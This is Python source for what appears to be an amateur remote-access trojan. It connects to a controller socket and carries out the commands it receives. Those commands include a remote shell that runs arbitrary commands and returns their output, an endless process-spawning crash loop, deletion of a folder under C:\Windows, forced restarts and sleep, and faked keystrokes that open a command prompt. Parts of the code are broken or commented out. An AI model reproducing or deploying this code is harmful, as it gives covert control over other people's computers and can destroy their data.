import socket

import os
import keyboard
import os
from time import sleep
#from vidstream import ScreenShareClient

import shutil
import subprocess

ip = '127.0.0.1'

port = 8080
s = socket.socket(socket.AF_INET,socket.SOCK_STREAM)
#s.settimeout(10)
s.connect((ip,port))
while True :
    cmd = s.recv(1024).decode()
    
    
    print(cmd)
   # print(cmd1)
    
        
        
    
    
   
    cmd = s.recv(1024).decode()
   
    if cmd == "shutdown":
        os.system('start')
        cmd = s.recv(1024)
    if cmd =="sleep":
        os.system("rundll32.exe powrprof.dll,SetSuspendState 0,1,0")
        cmd = s.recv(1024)
    if cmd == "hack":
        keyboard.press_and_release("left windows +R")
        sleep(0.1)
        keyboard.write("cmd")
        sleep(0.1)
        keyboard.press_and_release("enter")
        sleep(0.1)
        keyboard.write("color a ")
        sleep(0.1)
        keyboard.press_and_release("enter")
        sleep(0.3)
        keyboard.write("dir/s")
        sleep(0.3)
        keyboard.press_and_release("enter")
        cmd = s.recv(1024)
    
    if cmd == "opencmd":
     while True:
        path = s.recv(1024).decode()
        
        output = subprocess.getoutput(path)
        s.sendall(output.encode())
        print("Sent output:", output)
        if path == "echo":
           pat = s.recv(1024).decode()
           output = subprocess.getoutput(pat)
      
           print("Sent output:", output)
        
           if  pat == "echo":
              pa = s.recv(1024).decode()
              with open(pa, "w") as file:
               file.write("Hello, world!")
              f = open(pa, 'r')
       
           
           
      


      
        #print(output)

   
       
       
       
       
       
       
    if cmd == "crash":
       while True:
           os.system('start')
           cmd = s.recv(1024)

  # if cmd == "camera":
     #  vid = cv2.VideoCapture(0)
  
       while(True):
      
    # Capture the video frame
    # by frame
       # ret, frame = vid.read()
  
    # Display the resulting frame
       # cv2.imshow('frame', frame)
      
    # the 'q' button is set as the
    # quitting button you may use any
    # desired button of your choice
       # if cv2.waitKey(1) & 0xFF == ord('q'):
          break
   
      # msg = cmd = s.recv(1024)
    
    
       
        
        #print (IP)
        
   
    if cmd == "files":
       IP = os.system('dir/s')
       cmd = s.recv(1024)
       print (IP)
       

    if cmd == "folders":
       PI = os.system('dir')
       #cmd = s.recv(1024)
       print (PI)
       s.send(IP)
       

    if cmd == "restart":
      os.system("shutdown /r /t 1")
      cmd = s.recv(1024)
  
    if cmd == "restr":
       os.system("shutdown /r /t 1")
       cmd = s.recv(1024)
    
      
       
    if cmd == "del_ho_sys":
       shutil.rmtree('C:\\Windows\\anu')
       cmd = s.recv(1024)
   
    if cmd == "delfile":
       pat = s.recv(1024).decode()
       output = subprocess.check_output(pat, shell=True, universal_newlines=True)
      
       print("Sent output:", output)
    
       

    if cmd == "ip":
        output = subprocess.check_ouptut("cd Desktop&dir",shell = True)
        s.send(output.encode())
   
    
       
    
   
       
    #if cmd == "dir":
        
      #  commands = os.system('dir/s')
       # print(commands)
        #s.send(commands.encode())
    


    



       
        
   

        
